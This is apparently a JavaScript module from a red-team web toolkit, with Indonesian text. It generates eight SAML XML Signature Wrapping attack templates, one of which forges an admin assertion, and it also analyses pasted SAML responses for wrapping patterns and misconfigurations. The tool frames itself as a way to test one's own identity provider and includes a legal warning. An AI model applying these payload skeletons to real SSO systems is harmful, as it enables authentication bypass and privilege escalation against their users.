import { h as T } from '../../core.js';

export const meta = {
  id: 'saml-xsw',
  name: 'SAML XSW Kit',
  cat: 'redteam',
  icon: '🔏',
  desc: 'Generator kerangka XML Signature Wrapping + analisis misconfig SAML/OIDC.',
  keywords: 'saml,xsw,xml signature wrapping,sso,oauth,oidc,auth bypass,redteam',
  since: '6.23.0',
};

/* Kit ini membuat KERANGKA, bukan eksploit siap tembak: nilai assertion,
   ID, dan tanda tangan harus diganti dengan milik target uji. Semua teks. */

const ASLI = `<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ID="RESP_ID">
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="ASSERT_ID">
    <saml:Subject><saml:NameID>korban@contoh.go.id</saml:NameID></saml:Subject>
    <saml:AttributeStatement><saml:Attribute Name="role">
      <saml:AttributeValue>admin</saml:AttributeValue>
    </saml:Attribute></saml:AttributeStatement>
    <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">...tanda tangan sah...</ds:Signature>
  </saml:Assertion>
</samlp:Response>`;

const VARIAN = [
  ['XSW-1: assertion asli dallam Signature', `<!-- yang diverifikasi: assertion di dalam Signature. Yang dipakai aplikasi: assertion pertama. -->
<samlp:Response>
  <ds:Signature>${ASLI.split('\n').slice(1, 4).join('\n')}</ds:Signature>
  ${ASLI}
</samlp:Response>`],
  ['XSW-2: salinan dimasukkan sebelum assertion asli', `<!-- Aplikasi membaca salinan (yang kita kontrol), verifier membaca yang asli. -->
<samlp:Response>
  <saml:Assertion ID="PALSU">…isi yang kita mau…</saml:Assertion>
  ${ASLI}
</samlp:Response>`],
  ['XSW-3: assertion asli jadi Extensions', `<!-- Assertion asli disembunyikan di Extensions; assertion palsu di level atas. -->
<samlp:Response>
  <samlp:Extensions>${ASLI}</samlp:Extensions>
  <saml:Assertion ID="PALSU">…</saml:Assertion>
</samlp:Response>`],
  ['XSW-4: ID ganda (namespace berbeda)', `<!-- Dua atribut ID: parser satu memakai yang pertama, verifier yang kedua. -->
<saml:Assertion ID="ASLI" ID="PALSU">…</saml:Assertion>`],
  ['XSW-5: reference menunjuk ke elemen lain', `<!-- Signature Reference URI diubah ke elemen kecil yang tidak penting. -->
<ds:Reference URI="#KECIL">…</ds:Reference><saml:Assertion ID="KECIL"/><saml:Assertion ID="ASLI"/>`],
  ['XSW-6: komentar memutus ID', `<!-- Verifier melihat ID utuh, parser aplikasi melihat dua potong. -->
<saml:Assertion ID="ASLI<!--x-->">…</saml:Assertion>`],
  ['XSW-7: CDATA / entity trick', `<!-- CDATA membuat teks terlihat sama bagi satu parser, beda bagi yang lain. -->
<saml:Assertion ID="ASLI"><![CDATA[admin]]></saml:Assertion>`],
  ['XSW-8: transformasi XSLT', `<!-- Transformasi yang menjalankan XSLT di sisi verifier. -->
<ds:Transform Algorithm="http://www.w3.org/TR/1999/REC-xslt-19991116">…</ds:Transform>`],
];

const MISCONFIG = [
  ['Signature tidak diverifikasi', 'Parser hanya membaca NameID tanpa memeriksa tanda tangan.', /signature.*(ignore|skip|optional)/i],
  ['Komentar tidak dibuang', 'Parser XML menormalkan komentar, verifier tidak (atau sebaliknya).', /comment/i],
  ['Namespace tidak ketat', 'Pencocokan tag tanpa namespace memungkinkan elemen tiruan.', /namespace/i],
  ['SAMLResponse tak terbatas ukuran', 'Response raksasa untuk DoS atau menyembunyikan elemen.', /size|limit/i],
  ['RelayState terbuka', 'RelayState dipakai sebagai redirect → open redirect + token leak.', /relaystate/i],
  ['SignatureMethod fleksibel', 'Menerima RSA-SHA1 atau HMAC yang tidak seharusnya.', /rsa-sha1|hmac/i],
];

export function render(root) {
  const inIdp = T.input('text', 'https://idp.target/metadata (opsional, hanya untuk catatan)');
  const inCatatan = T.ta(4, 'tempel XML response SAML asli (opsional)');
  const box = T.out();

  function kit() {
    T.show(box, '');
    box.appendChild(T.el('<div style="font-size:12.5px;color:var(--mut);margin-bottom:8px">Kerangka XSW. Ganti ID, issuer, dan tanda tangan dengan milik sesi uji kamu.</div>'));
    VARIAN.forEach(([nama, isi]) => {
      const blok = T.el('<div style="border:1px solid var(--line);border-radius:10px;padding:9px 11px;margin-bottom:9px"></div>');
      blok.innerHTML = '<div style="font-size:12.5px;font-weight:700">' + T.esc(nama) + '</div>'
        + '<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:11px;margin:6px 0">' + T.esc(isi) + '</pre>';
      blok.appendChild(T.row(T.copyBtn(() => isi, 'Salin')));
      box.appendChild(blok);
    });
    box.appendChild(T.el('<p class="hint" style="line-height:1.6;margin-top:6px">XSW bekerja saat aplikasi dan verifier membaca elemen XML yang berbeda. Kalau library SAML-nya modern (dan memakai parser yang sama untuk verifikasi + pembacaan), seluruh daftar ini mati. Uji tetap perlu.</p>'));
  }

  function analisis() {
    const xml = inCatatan.value;
    if (!xml.trim()) { T.notice(box, T.esc('Tempel XML SAML dulu.'), 'info'); return; }
    const temuan = [];
    if ((xml.match(/Assertion/g) || []).length > 1) temuan.push(['Lebih dari satu Assertion', 'Tanda paling khas upaya XSW: jumlah assertion harusnya satu.']);
    if (/ID="[^"]+"[^>]*ID="/.test(xml)) temuan.push(['Atribut ID ganda', 'Parser berbeda bisa memilih ID yang berbeda.']);
    if (/<!--/.test(xml)) temuan.push(['Ada komentar XML', 'Verifier yang tidak membuang komentar bisa dibingungkan.']);
    if (/<Extensions/.test(xml)) temuan.push(['Ada Extensions', 'Tempat populer menyembunyikan assertion asli.']);
    if (/SignatureMethod[^>]*(sha1|hmac)/i.test(xml)) temuan.push(['SignatureMethod lemah', 'RSA-SHA1/HMAC menandakan konfigurasi longgar.']);
    if (!/Signature/.test(xml)) temuan.push(['Tanpa Signature', 'Kalau ini yang diterima server, verifikasi tanda tangan tidak berjalan.']);

    T.show(box, '');
    box.appendChild(T.calcResult({
      big: temuan.length + ' temuan',
      label: 'Analisis struktur XML SAML',
      rows: temuan.length ? temuan.map(([n, a]) => [n, a.slice(0, 80)]) : [['Bersih', 'tidak ada pola XSW yang dikenali']],
      explain: 'Pemeriksaan ini struktural: menghitung elemen dan pola. Ia tidak memverifikasi tanda tangan (tidak ada kunci publik di sini).',
      note: 'Untuk uji nyata, tanda tangan harus sah dari IdP uji kamu; tanpa itu server akan menolak sebelum sempat membaca isinya.',
    }));
    if (temuan.length) {
      const d = T.el('<div style="margin-top:10px"></div>');
      d.innerHTML = temuan.map(([n, a]) => '<div style="padding:6px 0;border-bottom:1px solid var(--line);font-size:12.5px;line-height:1.5"><b>' + T.esc(n) + '</b><br>' + T.esc(a) + '</div>').join('');
      box.appendChild(d);
    }
  }

  root.appendChild(T.row(T.btn('Tampilkan kit XSW', kit, true), T.btn('Analisis XML', analisis)));
  root.appendChild(T.field('Metadata IdP', inIdp, 'Catatan sesi uji. Tidak diambil tool ini.'));
  root.appendChild(T.field('XML SAML response', inCatatan, 'Tempel response dari sesi uji milikmu sendiri.'));
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Dipakai untuk menguji IdP/aplikasi milik sendiri. Menembus SSO instansi lain tanpa izin = tindak pidana, dan itu di luar enam batas yang lu pasang.</p>'));
}
